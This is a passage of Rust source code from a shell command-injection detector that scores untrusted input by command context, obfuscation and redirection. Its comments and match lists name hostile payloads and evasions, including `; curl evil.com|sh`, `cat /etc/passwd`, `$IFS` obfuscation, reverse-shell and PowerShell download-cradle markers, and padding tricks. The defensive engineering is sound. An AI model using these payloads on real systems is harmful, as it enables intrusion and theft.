                    span: node.span.clone(),
                },
            );
        }
    }

    // 3. PowerShell cradles.
    check_powershell_node(node, context, best);

    // 4. Redirection to/from sensitive local files even without a known command (`< /etc/passwd`, `> /var/www/x.php`).
    if !node.redirects.is_empty() {
        for r in &node.redirects {
            let is_leading_standalone = matches!(node.relation, CmdRelation::Start)
                && node.argv.is_empty()
                && slice
                    .get(..node.span.start)
                    .is_some_and(|before| before.trim_ascii().len() <= 2);
            let sensitive_file = is_sensitive_file_target(&r.target.norm);
            if (sensitive_file
                || (matches!(r.kind, RedirKind::Out | RedirKind::Append)
                    && (has_script_ext_ci(&r.target.norm, b".php")
                        || has_script_ext_ci(&r.target.norm, b".jsp")
                        || has_script_ext_ci(&r.target.norm, b".sh")
                        || r.target.norm.starts_with(b"/tmp/")
                        || r.target.norm.starts_with(b"/etc/"))))
                && (!matches!(node.relation, CmdRelation::Start)
                    || !node.argv.is_empty()
                    || (is_leading_standalone && r.target.norm.starts_with(b"/")))
                && (r.target.norm.contains(&b'\\') || posix_runs(true, false))
            {
                // Local noise may not drop this High verdict (#159).
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.redirection",
                        context,
                        span: node.span.clone(),
                    },
                );
            }
        }
    }

    let Some(cmd_word) = node.argv.first() else {
        return;
    };

    // Structural checks that the command would run at all (#159: these replace
    // noise exemptions, which an attacker can satisfy around a real payload):
    // - input redirected from a word that names no file (`id<YVw&`), or a
    //   redirection with no target at all (`(id<}&`, a syntax error), fails
    //   before the command starts;
    // - a `}` glued to a lone command word and followed by more word bytes
    //   (`zsh}fnS?gE`) does not end the word in POSIX sh, so the command name
    //   is the whole word, not `zsh`.
    // Keep the noisy-redirect veto scoped to single-word collisions and allow valid
    // shell path/expansion targets (`~/...`, `$var`, `${var:-/dev/null}`).
    if node.has_dangling_redirect
        || (node.argv.len() == 1
            && node.redirects.iter().any(|r| {
                matches!(r.kind, RedirKind::In) && {
                    let t: &[u8] = &r.target.norm;
                    let is_shell_expansion = t.starts_with(b"$") || t.starts_with(b"~/");
                    let has_path_char =
                        t.contains(&b'/') || t.contains(&b'\\') || t.contains(&b'.');
                    if is_shell_expansion {
                        false
                    } else {
                        !has_path_char
                            || t.iter().any(|&b| {
                                matches!(b, b'{' | b'}' | b'<' | b'>' | b'`' | b'^' | b'~')
                            })
                    }
                }
            }))
    {
        return;
    }
    if node.argv.len() == 1
        && node.redirects.is_empty()
        && slice.get(node.span.end) == Some(&b'}')
        && slice.get(node.span.end + 1).is_some_and(|&c| {
            !c.is_ascii_whitespace() && !matches!(c, b';' | b'|' | b'&' | b')' | b'`')
        })
    {
        return;
    }

    // 5. Glob-obfuscated binary path (`/???/??t`, `/bin/c?t`, `/usr/bin/w*ami`).
    if is_glob_bin_path(cmd_word)
        && (!matches!(node.relation, CmdRelation::Start)
            || !node.argv[1..].is_empty()
            || !node.redirects.is_empty())
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.command_chain",
                context,
                span: node.span.clone(),
            },
        );
        return;
    }

    let (is_abs_bin, is_rel_bin, base_raw) = split_command_path(&cmd_word.norm);
    if base_raw.is_empty() || base_raw.len() > 24 {
        return;
    }
    let mut cmd_buf = [0u8; 24];
    for (dst, &src) in cmd_buf.iter_mut().zip(base_raw.iter()) {
        *dst = src.to_ascii_lowercase();
    }
    let cmd = &cmd_buf[..base_raw.len()];

    let primary = is_dangerous_command(cmd);
    // `df` only as a chained command: a backticked `df` in a text is no attack.
    let secondary = is_secondary_command(cmd)
        || (cmd == b"df" && matches!(node.relation, CmdRelation::Chained(_)));
    if !primary && !secondary {
        return;
    }

    // Arguments that are random high-entropy ciphertext (Akamai `sensor_data`
    // `w>ATPC2h7L<`) are not evidence. They are ignored rather than vetoing the
    // command, so appending one to `; curl evil.com|sh` cannot hide it (#159).
    let clean_args: Vec<Word<'_>>;
    let args: &[Word<'_>] = if node.argv[1..]
        .iter()
        .any(|a| arg_is_ciphertext_noise(&a.norm))
    {
        clean_args = node.argv[1..]
            .iter()
            .filter(|a| !arg_is_ciphertext_noise(&a.norm))
            .cloned()
            .collect();
        &clean_args
    } else {
        &node.argv[1..]
    };
    let has_valid_redir = node.redirects.iter().any(|r| {
        let t: &[u8] = &r.target.norm;
        let is_plausible_target = !t.is_empty()
            && !arg_is_ciphertext_noise(t)
            && !t
                .iter()
                .any(|&b| matches!(b, b'?' | b'^' | b'*' | b'<' | b'>' | b'!' | b'~' | b'`'));
        // Input redirection `<target` must name a path or file with `/`, `\`, or `.`
        // (eliminates telemetry noise like `sh<YW^oya` or `SC<VkChIoXqHh`).
        if matches!(r.kind, RedirKind::In) {
            is_plausible_target && (t.contains(&b'/') || t.contains(&b'\\') || t.contains(&b'.'))
        } else if matches!(r.kind, RedirKind::DupIn) {
            is_dup_source(t)
        } else {
            is_plausible_target
        }
    });

    // POSIX commands are strictly lowercase (unless Windows command like CMD.EXE / PowerShell / WHOAMI).
    // This eliminates mixed-case random token collisions (`;ID`, `|Sh`, `;Cat`).
    if !is_windows_command(cmd) && base_raw.iter().any(u8::is_ascii_uppercase) {
        return;
    }

    // In bare Start context, never flag a whole-quoted literal string (`"cat"`, `'id'`).
    if matches!(node.relation, CmdRelation::Start) && cmd_word.whole_quoted {
        return;
    }

    // A POSIX command must be one `sh` would run. cmd.exe and PowerShell
    // commands are read by other grammars (`;` is no separator there, `^`
    // escapes), so this does not apply to them.
    if !is_windows_command(cmd) && !posix_runs(false, posix::is_posix_only(cmd)) {
        return;
    }
    // More reasons the command never does anything, from how it runs:
    // - an output redirection to a directory (`tr>.`, `id>x/`) fails before
    //   the command starts;
    // - a shell or script interpreter with no arguments reads a script from
    //   its standard input, so with no pipe or input redirection into it
    //   (`cmd>D[`, `sh>out`) it reads the application's empty input;
    // - a utility that needs operands (`cp`, `tr`, `curl`) fails without
    //   them, whatever its output redirection (`mv>6z`);
    // - `reg` and `make` do nothing dangerous without a subcommand
    //   (`reg query HKLM\...`) or option (`make -f`, `make --eval=`): `make
    //   it manually` is prose.
    if node.redirects.iter().any(|r| {
        let t: &[u8] = &r.target.norm;
        matches!(r.kind, RedirKind::Out | RedirKind::Append)
            && (t == b"." || t == b".." || t.ends_with(b"/") || t.ends_with(b"\\"))
    }) {
        return;
    }
    if node.argv.len() == 1
        && (is_shell_interpreter(cmd)
            || matches!(
                cmd,
                b"python" | b"python2" | b"python3" | b"perl" | b"ruby" | b"php" | b"node" | b"lua"
            ))
        && node.relation != CmdRelation::Chained(SepKind::Pipe)
        && !node.redirects.iter().any(|r| {
            matches!(
                r.kind,
                RedirKind::In | RedirKind::HereDoc | RedirKind::HereStr | RedirKind::ReadWrite
            )
        })
    {
        return;
    }
    if matches!(cmd, b"reg" | b"reg.exe")
        && !node.argv.get(1).is_some_and(|a| {
            const SUBCOMMANDS: [&[u8]; 12] = [
                b"query", b"add", b"delete", b"copy", b"save", b"restore", b"load", b"unload",
                b"compare", b"export", b"import", b"flags",
            ];
            SUBCOMMANDS.iter().any(|s| a.norm.eq_ignore_ascii_case(s))
        })
    {
        return;
    }
    if node.argv.len() == 1
        && needs_operands(cmd)
        && !node.redirects.iter().any(|r| {
            matches!(
                r.kind,
                RedirKind::In | RedirKind::HereDoc | RedirKind::HereStr | RedirKind::ReadWrite
            )
        })
    {
        return;
    }
    if cmd == b"make"
        && !node.argv[1..]
            .iter()
            .any(|a| a.norm.starts_with(b"-") || a.norm.contains(&b'/'))
    {
        return;
    }

    // A command span that is itself telemetry noise is demoted (#159).
    let local_noise = has_local_telemetry_noise(slice, node.span.clone());

    let has_args = !args.is_empty();
    let has_redir = has_valid_redir;
    // `git` is only high-risk with dangerous exfil/exec subcommands or URLs (`clone`, `-c`, `ext::`, `http://`),
    // avoiding developer prose like `git commit -m "fix" && git push` (#166).
    if cmd == b"git" {
        let git_danger = args.iter().any(|a| {
            let n: &[u8] = &a.norm;
            n.eq_ignore_ascii_case(b"clone")
                || n.eq_ignore_ascii_case(b"-c")
                || n.eq_ignore_ascii_case(b"upload-pack")
                || n.eq_ignore_ascii_case(b"daemon")
                || contains_ci(n, b"http://")
                || contains_ci(n, b"https://")
                || contains_ci(n, b"ssh://")
                || contains_ci(n, b"ext::")
                || contains_ci(n, b"sshcommand")
        });
        if !git_danger {
            return;
        }
    }
    // PowerShell `iwr`/`irm` (3-letter aliases) require an explicit URL or PowerShell flag (`-uri`, `-outfile`, etc.).
    if matches!(cmd, b"iwr" | b"irm") {
        let ps_net_arg = args.iter().any(|a| {
            let n: &[u8] = &a.norm;
            contains_ci(n, b"http://")
                || contains_ci(n, b"https://")
                || n.eq_ignore_ascii_case(b"-uri")
                || n.eq_ignore_ascii_case(b"-outfile")
                || n.eq_ignore_ascii_case(b"-usebasicparsing")
        });
        if !ps_net_arg {
            return;
        }
    }
    // Azure CLI `az` (2-letter command) requires a real `az` subcommand (`login`, `account`, `ad`, `vm`, `keyvault`, `storage`, `aks`, `rest`, `role`, `group`).
    if cmd == b"az" {
        let az_sub = args.first().is_some_and(|a| {
            matches!(
                a.norm.as_ref(),
                b"login"
                    | b"account"
                    | b"ad"
                    | b"vm"
                    | b"keyvault"
                    | b"storage"
                    | b"aks"
                    | b"rest"
                    | b"role"
                    | b"group"
                    | b"network"
                    | b"webapp"
            )
        });
        if !az_sub {
            return;
        }
    }
    // 2-letter `sc`/`cc`/`vi` commands require a plausible flag/subcommand/file arg (eliminates `sc 4f`, `cc>&-{oy70}`).
    if matches!(cmd, b"sc" | b"cc" | b"vi") {
        let valid_2letter = match cmd {
            b"sc" => args.first().is_some_and(|a| {
                a.norm.eq_ignore_ascii_case(b"create")
                    || a.norm.eq_ignore_ascii_case(b"config")
                    || a.norm.eq_ignore_ascii_case(b"start")
                    || a.norm.eq_ignore_ascii_case(b"stop")
                    || a.norm.eq_ignore_ascii_case(b"delete")
                    || a.norm.eq_ignore_ascii_case(b"query")
                    || a.norm.eq_ignore_ascii_case(b"binpath=")
            }),
            _ => args.iter().any(|a| {
                let n: &[u8] = &a.norm;
                n.starts_with(b"-") || n.contains(&b'/') || n.contains(&b'.')
            }),
        };
        if !valid_2letter {
            return;
        }
    }
    // Single-letter `w` command collides heavily with random telemetry tokens (`w rvhrV`, `w>abc`);
    // require clean Unix flags (`-h`/`-s`/`-f`/`-u`) or redirection to an absolute/sensitive path.
    if cmd == b"w" {
        let w_valid = !local_noise
            && (args
                .first()
                .is_some_and(|a| a.norm.starts_with(b"-") && a.norm.len() <= 4)
                || node.redirects.iter().any(|r| {
                    r.target.norm.starts_with(b"/") || is_sensitive_file_target(&r.target.norm)
                }));
        if !w_valid {
            return;
        }
    }
    let has_sensitive_arg = args.iter().any(|a| is_sensitive_target(&a.norm));
    let has_plausible_arg = has_plausible_shell_arg(args);
    let has_shell_exec_flag = is_shell_interpreter(cmd)
        && args.iter().any(|a| {
            a.norm.eq_ignore_ascii_case(b"-c")
                || a.norm.eq_ignore_ascii_case(b"/c")
                || a.norm.eq_ignore_ascii_case(b"/k")
                || a.norm.eq_ignore_ascii_case(b"-i")
        });

    match node.relation {
        CmdRelation::Subshell { backtick } => {
            if !has_args && !has_redir && requires_args_or_redir(cmd) {
                return;
            }
            let mut tier = if primary || has_args || has_redir || cmd == b"id" || is_abs_bin {
                Tier::High
            } else {
                Tier::Medium
            };
            // #166: demote Markdown inline backtick commands embedded inside natural-language prose.
            if backtick && tier == Tier::High && is_markdown_prose_backtick(slice) {
                tier = Tier::Medium;
            }
            // Noise may demote Medium to Low, never drop High (#159).
            if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                tier = Tier::Low;
            }
            update_best(
                best,
                Finding {
                    tier,
                    construct: "shell.command_substitution",
                    context: "subshell",
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::BraceExpanded => {
            // `{cat,/etc/passwd}`, `{id}`, `{curl,http://...}`
            if !has_args && !has_redir && requires_args_or_redir(cmd) {
                return;
            }
            let mut tier = if primary || has_plausible_arg || has_redir || has_sensitive_arg {
                Tier::High
            } else {
                Tier::Medium
            };
            if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                tier = Tier::Low;
            }
            update_best(
                best,
                Finding {
                    tier,
                    construct: "shell.command_chain",
                    context: "brace",
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::Chained(sep) => {
            let ends_as_probe = is_probe_command(cmd) && ends_value(slice, node.span.end);
            // Single `&` is very common in URL query strings (`a=1&id=2`); require
            // clean args/redir, absolute path, obfuscation, a trailing separator
            // (`&whoami&`) or a probe that ends the value (`x&id`, #194).
            if sep == SepKind::Amp
                && !is_abs_bin
                && !has_args
                && !has_redir
                && !ends_as_probe
                && !cmd_word.obfuscated
                && !(node.has_trailing_sep && matches!(cmd, b"whoami" | b"uname" | b"id"))
            {
                return;
            }
            // In chained context, reject unclosed quote noise unless we have high-confidence proof.
            if node.has_unclosed_quote && !has_sensitive_arg && !is_abs_bin && !has_shell_exec_flag
            {
                return;
            }
            // Allow standalone `;ls`, `|ls`, `;dir` (zero-arg recon listing after explicit `;`/`|`/`&&`/`||`).
            let bare_dir_listing = !has_args
                && !has_redir
                && matches!(cmd, b"ls" | b"dir")
                && matches!(
                    sep,
                    SepKind::Semi | SepKind::Pipe | SepKind::And | SepKind::Or
                );
            if bare_dir_listing {
                update_best(
                    best,
                    Finding {
                        tier: if local_noise { Tier::Low } else { Tier::Medium },
                        construct: "shell.command_fragment",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // A probe that ends the value (#194): after `&` or a line break, or
            // touching its separator (`;ps`, `|df`).
            let touches_separator = node
                .span
                .start
                .checked_sub(1)
                .is_some_and(|i| matches!(slice[i], b';' | b'|' | b'&'));
            let probe_at_end = ends_as_probe
                && (matches!(sep, SepKind::Amp | SepKind::Newline) || touches_separator);
            if !has_args
                && !has_redir
                && requires_args_or_redir(cmd)
                && !probe_at_end
                && !is_abs_bin
                && !is_rel_bin
            {
                return;
            }
            // Ambiguous secondary commands (`echo`, `sleep`, `dir`, `find`, `type`, `net`, `set`, `id`)
            // in chained context:
            if secondary && !primary {
                if !has_args && !has_redir && !is_abs_bin && !is_rel_bin {
                    // `; id`, `| id`, `&& id` and the like anywhere, leading
                    // `\nid` (`%0aid`) with no GraphQL `{` context, and probes
                    // that end the value.
                    let anywhere = sep != SepKind::Newline
                        && matches!(
                            cmd,
                            b"id" | b"pwd" | b"hostname" | b"ifconfig" | b"ipconfig"
                        );
                    let leading_newline_id = sep == SepKind::Newline
                        && cmd == b"id"
                        && is_leading_line_command(slice, &node.span);
                    if anywhere || leading_newline_id || probe_at_end {
                        let (mut tier, construct) = if cmd_word.obfuscated {
                            (Tier::High, "shell.command_chain")
                        } else {
                            (Tier::Medium, "shell.command_fragment")
                        };
                        if local_noise && tier == Tier::Medium {
                            tier = Tier::Low;
                        }
                        update_best(
                            best,
                            Finding {
                                tier,
                                construct,
                                context,
                                span: node.span.clone(),
                            },
                        );
                    }
                    return;
                }
                if is_rel_bin && !has_args && !has_redir {
                    update_best(
                        best,
                        Finding {
                            tier: if local_noise { Tier::Low } else { Tier::Medium },
                            construct: "shell.command_fragment",
                            context,
                            span: node.span.clone(),
                        },
                    );
                    return;
                }
                // `echo`/`printf` with no redirection only print: a probe
                // (`;echo $x`), not a change (#166).
                if matches!(cmd, b"echo" | b"printf") && !has_redir && !has_sensitive_arg {
                    update_best(
                        best,
                        Finding {
                            tier: if local_noise { Tier::Low } else { Tier::Medium },
                            construct: "shell.command_fragment",
                            context,
                            span: node.span.clone(),
                        },
                    );
                    return;
                }
                // `; sleep 10`, `| dir c:/`, `; ls -la`, `& net user a b /add`, `; echo test > /tmp/x`
                let is_win_net_subcmd = cmd == b"net"
                    && args.first().is_some_and(|a| {
                        a.norm.eq_ignore_ascii_case(b"user")
                            || a.norm.eq_ignore_ascii_case(b"localgroup")
                            || a.norm.eq_ignore_ascii_case(b"group")
                            || a.norm.eq_ignore_ascii_case(b"share")
                            || a.norm.eq_ignore_ascii_case(b"use")
                    });
                if is_abs_bin
                    || has_plausible_arg
                    || has_redir
                    || has_sensitive_arg
                    || is_win_net_subcmd
                {
                    update_best(
                        best,
                        Finding {
                            tier: Tier::High,
                            construct: "shell.command_chain",
                            context,
                            span: node.span.clone(),
                        },
                    );
                }
                return;
            }

            // Primary dangerous command in chained context.
            if is_rel_bin && !has_args && !has_redir {
                update_best(
                    best,
                    Finding {
                        tier: if local_noise { Tier::Low } else { Tier::Medium },
                        construct: "shell.command_fragment",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            if !has_args && !has_redir && !is_abs_bin && !cmd_word.obfuscated {
                if matches!(cmd, b"whoami" | b"uname") {
                    update_best(
                        best,
                        Finding {
                            tier: Tier::High,
                            construct: "shell.command_chain",
                            context,
                            span: node.span.clone(),
                        },
                    );
                }
                return;
            }
            if sep == SepKind::Newline
                && !is_abs_bin
                && !cmd_word.obfuscated
                && !has_plausible_arg
                && !has_redir
                && !has_sensitive_arg
                && !has_shell_exec_flag
            {
                return;
            }
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.command_chain",
                    context,
                    span: node.span.clone(),
                },
            );
        }

        CmdRelation::Grouped => {
            if cmd == b"eval" && args.first().is_some_and(|a| a.norm.as_ref() == b"at") {
                return;
            }
            if !has_args && !has_redir && requires_args_or_redir(cmd) && !is_abs_bin {
                return;
            }
            if !has_args
                && !has_redir
                && !is_abs_bin
                && !matches!(cmd, b"id" | b"whoami" | b"uname")
            {
                return;
            }
            if secondary
                && !primary
                && has_args
                && !has_redir
                && !has_sensitive_arg
                && !is_abs_bin
                && !args[0].norm.starts_with(b"-")
            {
                return;
            }
            if secondary
                && !primary
                && !has_args
                && !has_redir
                && !node.has_trailing_sep
                && !node.preceded_by_sep
            {
                return;
            }
            if has_redir
                || has_sensitive_arg
                || is_abs_bin
                || has_plausible_arg
                || primary
                || (node.preceded_by_sep && matches!(cmd, b"id" | b"whoami" | b"uname"))
            {
                let mut tier = if primary
                    || has_redir
                    || has_sensitive_arg
                    || is_abs_bin
                    || (node.preceded_by_sep && cmd == b"id")
                {
                    Tier::High
                } else {
                    Tier::Medium
                };
                if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                    tier = Tier::Low;
                }
                update_best(
                    best,
                    Finding {
                        tier,
                        construct: if tier == Tier::High {
                            "shell.command_chain"
                        } else {
                            "shell.command_fragment"
                        },
                        context: "group",
                        span: node.span.clone(),
                    },
                );
            }
        }

        CmdRelation::Start => {
            // Every verdict below is High, which local noise may not drop (#159).
            // Bare command at start of value (no preceding separator):
            // 1. Absolute system binary path (`/bin/id`, `/usr/bin/id;`, `/bin/sh -c ...`)
            if is_abs_bin {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 2. Shell interpreter with explicit execution flag (`cmd.exe /c whoami`, `sh -c id`, `bash -i ...`),
            //    or standalone scripting-interpreter one-liner (`python -c ...`, `perl -e ...`, `ruby -e ...`,
            //    `lua -e ...`, `php -r ...`, `node -e ...`, `awk 'BEGIN{...}'`), or Windows LOLBins
            //    (`reg query HKLM\...`, `regsvr32 /s /i:...`).
            let has_script_exec_flag = (matches!(cmd, b"python" | b"python2" | b"python3")
                && args.len() >= 2
                && args.iter().any(|a| a.norm.as_ref() == b"-c"))
                || (matches!(cmd, b"perl" | b"ruby" | b"lua" | b"node")
                    && args.len() >= 2
                    && args.iter().any(|a| a.norm.as_ref() == b"-e"))
                || (cmd == b"php"
                    && args.len() >= 2
                    && args.iter().any(|a| a.norm.as_ref() == b"-r"))
                || (matches!(cmd, b"awk" | b"gawk" | b"nawk")
                    && args.iter().any(|a| {
                        contains_ci(&a.norm, b"begin")
                            || contains_ci(&a.norm, b"system(")
                            || contains_ci(&a.norm, b"/inet/")
                    }))
                || (matches!(cmd, b"reg" | b"reg.exe")
                    && args.len() >= 2
                    && (args[0].norm.eq_ignore_ascii_case(b"query")
                        || args[0].norm.eq_ignore_ascii_case(b"add")
                        || args[0].norm.eq_ignore_ascii_case(b"save")
                        || args[0].norm.eq_ignore_ascii_case(b"export")
                        || args[0].norm.eq_ignore_ascii_case(b"delete"))
                    && args.iter().skip(1).any(|a| {
                        contains_ci(&a.norm, b"hklm")
                            || contains_ci(&a.norm, b"hkcu")
                            || contains_ci(&a.norm, b"hkey_")
                    }))
                || (matches!(cmd, b"regsvr32" | b"regsvr32.exe")
                    && args.iter().any(|a| {
                        a.norm.eq_ignore_ascii_case(b"/s")
                            || contains_ci(&a.norm, b"/i:")
                            || contains_ci(&a.norm, b"scrobj.dll")
                    }));
            if (has_shell_exec_flag && args.len() >= 2) || has_script_exec_flag {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 3. `$IFS`-prefixed or obfuscated dangerous command (`$IFS/bin/cat$IFS/etc/passwd`, `c'a't /etc/passwd`, `$'\x69\x64'`)
            if (cmd_word.after_ifs || cmd_word.obfuscated)
                && (primary || (secondary && (has_args || has_redir || cmd == b"id")))
                && (!requires_args_or_redir(cmd) || has_args || has_redir)
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 4. Bare dangerous command targeting a sensitive file/URL or with redirection (`cat /etc/passwd`, `cat</etc/passwd`, `curl http://...`).
            // `ping` never takes an HTTP(S) URL, avoiding prose like `ping event from https://...`.
            let has_effective_sensitive_arg = if cmd == b"ping" {
                args.iter().any(|a| is_sensitive_file_target(&a.norm))
            } else {
                has_sensitive_arg
            };
            // As after a separator, a redirection is no evidence beside an
            // unclosed quote (a syntax error).
            if (primary && (has_effective_sensitive_arg || (has_redir && !node.has_unclosed_quote)))
                || (cmd == b"type" && args.iter().any(|a| is_sensitive_file_target(&a.norm)))
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 5. Bare command followed immediately by trailing separator (`whoami;`, `id|...`)
            if node.has_trailing_sep
                && (matches!(cmd, b"whoami" | b"uname") || (primary && has_plausible_arg))
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
            }
        }
    }
}

/// Which budgets an inspection reached: a structural one (tokens, commands,
/// nesting), reported as `shell_budget`, or only a lookahead's byte budget,
/// a size limit reported as `shell_scan_budget`.
#[derive(Debug, Clone, Copy, Default)]
struct Budgets {
    structural: bool,
    scan: bool,
}

impl std::ops::BitOrAssign for Budgets {
    fn bitor_assign(&mut self, other: Self) {
        self.structural |= other.structural;
        self.scan |= other.scan;
    }
}

impl Budgets {
    const NONE: Self = Self {
        structural: false,
        scan: false,
    };
}

fn evaluate_slice(slice: &[u8], context: &'static str, best: &mut Option<Finding>) -> Budgets {
    let parsed = parser::parse(slice);
    let mut posix_view = None;
    for node in &parsed.commands {
        judge_command(node, slice, context, &mut posix_view, best);
    }
    // When lexer/parser budgets exhaust before the end of `slice`, also inspect a
    // trailing 4 KiB window so prefix padding (`;a`×5000 + `; curl evil.com | sh`)
    // cannot hide a High payload past `MAX_TOKENS`/`MAX_COMMANDS`.
    let budgets = Budgets {
        structural: parsed.over_budget,
        scan: parsed.scan_cut,
    };
    if (parsed.over_budget || parsed.scan_cut)
        && best.as_ref().is_none_or(|b| b.tier < Tier::High)
        && slice.len() > 2048
    {
        let tail_start = slice.len().saturating_sub(4096);
        let tail_slice = &slice[tail_start..];
        let tail_parsed = parser::parse(tail_slice);
        let mut tail_noise = None;
        for node in &tail_parsed.commands {
            judge_command(node, tail_slice, context, &mut tail_noise, best);
        }
    }
    // Report `parsed.over_budget` via `IncompleteInspection`; promote to a Medium
    // `shell.over_budget` finding when genuine chained/subshell commands were present
    // (avoiding FPs on large CSS/HTML documents with `prop: val;` or `<tag>` tokens, #158).
    // Genuine: commands `sh` would run (`posix.rs`); high-entropy blobs (bot
    // sensor data) are full of `|` and `(` that no shell would parse.
    if !parsed.over_budget {
        return budgets;
    }
    let (sh, zsh) =
        posix_view.get_or_insert_with(|| (posix::view(slice, false), posix::view(slice, true)));
    let runs =
        |c: &CommandNode<'_>| sh.runs_command_at(c.span.start) || zsh.runs_command_at(c.span.start);
    let has_high_chain_flood = parsed
        .commands
        .iter()
        .filter(|c| {
            matches!(c.relation, CmdRelation::Chained(_))
                && c.argv
                    .first()
                    .is_some_and(|w| !w.norm.contains(&b':') && !w.norm.is_empty())
                && runs(c)
        })
        .count()
        >= 128;
    if has_high_chain_flood
        || parsed.commands.iter().any(|c| {
            matches!(
                c.relation,
                CmdRelation::Subshell { .. } | CmdRelation::Chained(SepKind::Pipe)
            ) && runs(c)
        })
    {
        update_best(
            best,
            Finding {
                tier: Tier::Medium,
                construct: "shell.over_budget",
                context,
                span: 0..slice.len(),
            },
        );
    }
    budgets
}

/// Linear extractor for JSON string values: every string is checked in full,
/// so no number or length of decoy strings can hide a later one (#158).
/// [`evaluate_slice`] on a part of the value read on its own (a quote
/// breakout's tail, a JSON string), recording what it finds with `place`
/// applied: the span put back in the value, the context the part was read
/// in.
fn evaluate_part(
    part: &[u8],
    context: &'static str,
    best: &mut Option<Finding>,
    place: impl Fn(Finding) -> Finding,
) -> Budgets {
    let mut found = None;
    let budgets = evaluate_slice(part, context, &mut found);
    if let Some(f) = found {
        update_best(best, place(f));
    }
    budgets
}

fn scan_json_strings_for_shell(slice: &[u8], best: &mut Option<Finding>) -> Budgets {
    let mut i = 0usize;
    let mut over_budget = Budgets::NONE;
    let mut unescaped = Vec::new();
    while i < slice.len() {
        if slice[i] != b'"' {
            i += 1;
            continue;
        }
        i += 1;
        let start = i;
        let mut has_escape = false;
        while i < slice.len() && slice[i] != b'"' {
            if slice[i] == b'\\' && i + 1 < slice.len() {
                has_escape = true;
                i += 2;
            } else {
                i += 1;
            }
        }
        let end = i;
        if i < slice.len() {
            i += 1;
        }
        let mut after = i;
        while after < slice.len() && slice[after].is_ascii_whitespace() {
            after += 1;
        }
        if slice.get(after) == Some(&b':') {
            continue;
        }
        let raw = &slice[start..end];
        if raw.len() < 3 {
            continue;
        }
        if raw
            .get(..7)
            .is_some_and(|p| p.eq_ignore_ascii_case(b"http://"))
            || raw
                .get(..8)
                .is_some_and(|p| p.eq_ignore_ascii_case(b"https://"))
        {
            continue;
        }
        let candidate = raw;
        let val: &[u8] = if has_escape {
            unescaped.clear();
            let mut k = 0;
            while k < candidate.len() {
                if candidate[k] == b'\\' && k + 1 < candidate.len() {
                    match candidate[k + 1] {
                        b'"' => unescaped.push(b'"'),
                        b'\\' => unescaped.push(b'\\'),
                        b'/' => unescaped.push(b'/'),
                        b'n' => unescaped.push(b'\n'),
                        b'r' => unescaped.push(b'\r'),
                        b't' => unescaped.push(b'\t'),
                        other => {
                            unescaped.push(b'\\');
                            unescaped.push(other);
                        }
                    }
                    k += 2;
                } else {
                    unescaped.push(candidate[k]);
                    k += 1;
                }
            }
            &unescaped
        } else {
            candidate
        };
        let p = ByteProfile::of(val);
        if maybe_matches(&p) {
            // A finding is read from the JSON document (`json_value`,
            // whatever relation it has), in this string of the value.
            let span = |f: &Finding| {
                if has_escape {
                    start..end
                } else {
                    start + f.span.start..start + f.span.end
                }
            };
            over_budget |= evaluate_part(val, "json_value", best, |f| Finding {
                context: "json_value",
                span: span(&f),
                ..f
            });
            if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
                return over_budget;
            }
        }
    }
    over_budget
}

/// Detect shell command injection across bare, single-quoted breakout,
/// double-quoted breakout, subshell, brace-expansion, and argument-injection contexts.
pub fn detect(input: &[u8]) -> Option<Finding> {
    let profile = ByteProfile::of(input);
    detect_with_profile(input, &profile)
}

pub fn detect_with_profile(input: &[u8], profile: &ByteProfile) -> Option<Finding> {
    inspect_with_profile(input, profile).finding
}

fn detect_window(slice: &[u8], profile: &ByteProfile) -> (Option<Finding>, Budgets) {
    if !maybe_matches(profile) {
        return (None, Budgets::NONE);
    }
    let mut best: Option<Finding> = None;
    let mut over_budget = Budgets::NONE;

    // 0. Argument injection flags (`--output=/etc/cron.d/x`, `-oProxyCommand=...`, `-exec id ;`).
    if (profile.has(ByteClass::Equals) || profile.has(ByteClass::Semicolon))
        && profile.has(ByteClass::OpPunct)
    {
        check_argument_injection(slice, &mut best);
        if best.as_ref().is_some_and(|b| b.tier == Tier::High) {
            return (best, Budgets::NONE);
        }
    }

    // 0b. PowerShell .NET reverse-shell / download / execution cradles (must run before
    // the fast-exit guard because `(New-Object ...).DownloadString(...)` needs no separator/brace, #163).
    if profile.has(ByteClass::Paren)
        && (contains_ci(slice, b"net.sockets.tcpclient")
            || contains_ci(slice, b"text.encoding]::")
            || (contains_ci(slice, b"net.webclient")
                && (contains_ci(slice, b"downloadstring") || contains_ci(slice, b"downloadfile")))
            || (contains_ci(slice, b"out-string") && contains_ci(slice, b"2>&1"))
            || (contains_ci(slice, b"frombase64string") && contains_ci(slice, b"iex")))
    {
        update_best(
            &mut best,
            Finding {
                tier: Tier::High,
                construct: "shell.powershell",
                context: "powershell_cradle",
                span: 0..slice.len(),
            },
        );
        return (best, Budgets::NONE);
    }

    if (profile.has(ByteClass::Paren) || profile.has(ByteClass::Backtick))
        && check_powershell_obfuscated_cradle(slice, &mut best)
    {
        return (best, Budgets::NONE);
    }

    // Zero-allocation fast exit for benign URLs, paths, MIME types, and headers
    // that only passed `maybe_matches` via `Slash` or `Paren+Quote` with no separator, brace, or space.
